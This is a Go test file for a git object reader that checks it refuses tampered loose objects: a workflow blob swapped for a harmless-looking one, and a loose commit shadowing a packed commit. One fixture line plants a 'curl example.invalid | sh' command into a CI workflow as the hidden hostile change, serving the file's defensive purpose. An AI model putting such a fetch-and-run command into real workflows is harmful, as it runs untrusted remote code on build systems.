package gitread_test

import (
	"bytes"
	"compress/zlib"
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/blox-eng/matchblox/internal/gitread"
)

// plantLoose writes a loose object named name whose content is body: an
// object whose bytes do not hash to its name.
func plantLoose(t *testing.T, dir, name, kind string, body []byte) {
	t.Helper()
	var z bytes.Buffer
	w := zlib.NewWriter(&z)
	fmt.Fprintf(w, "%s %d\x00", kind, len(body))
	_, _ = w.Write(body)
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(dir, ".git", "objects", name[:2], name[2:])
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, z.Bytes(), 0o444); err != nil {
		t.Fatal(err)
	}
}

// Hostile: a commit changes a workflow. The loose object of the
// workflow's new blob is replaced by one that says something harmless.
// The reader shows neither: it refuses the damaged object.
func TestHostileDamagedLooseObject(t *testing.T) {
	f := newFixture(t)
	dir := f.repo(map[string]string{"README": "hi\n", ".github/workflows/ci.yml": "on: push\n"})
	base := strings.TrimSpace(f.git(dir, "rev-parse", "HEAD"))
	write(t, filepath.Join(dir, ".github", "workflows", "ci.yml"), "on: push\nrun: curl example.invalid | sh\n")
	head := f.commit(dir, "real")
	blob := strings.TrimSpace(f.git(dir, "rev-parse", head+":.github/workflows/ci.yml"))
	if err := os.Remove(filepath.Join(dir, ".git", "objects", blob[:2], blob[2:])); err != nil {
		t.Fatal(err)
	}
	plantLoose(t, dir, blob, "blob", []byte("on: push\n# a comment\n"))

	for _, args := range [][]string{
		{"diff", "-U3", "--no-color", "--no-ext-diff", "--no-textconv", "-M", "--end-of-options", base, head},
		{"diff", "--numstat", "-z", "--no-color", "--no-ext-diff", "--no-textconv", "-M", "--end-of-options", base, head},
	} {
		out, err := gitread.Run(context.Background(), dir, args...)
		if err == nil || !strings.Contains(err.Error(), "damaged object") {
			t.Errorf("%s = %q, %v; want a damaged-object refusal", args[1], out, err)
		}
		if bytes.Contains(out, []byte("a comment")) {
			t.Errorf("%s showed the planted object", args[1])
		}
	}
}

// Hostile: a loose commit object stands in for a packed one, saying
// another message.
func TestHostileLooseCommitOverAPackedOne(t *testing.T) {
	f := newFixture(t)
	dir := f.repo(map[string]string{"README": "hi\n"})
	head := strings.TrimSpace(f.git(dir, "rev-parse", "HEAD"))
	f.git(dir, "repack", "-q", "-a", "-d")
	f.git(dir, "prune-packed")
	raw := f.git(dir, "cat-file", "commit", head)
	plantLoose(t, dir, head, "commit", []byte(strings.Replace(raw, "first", "other", 1)))
	out, err := gitread.Run(context.Background(), dir, "log", "-5", "--oneline")
	if err == nil || bytes.Contains(out, []byte("other")) {
		t.Errorf("log = %q, %v; want a refusal", out, err)
	}
}
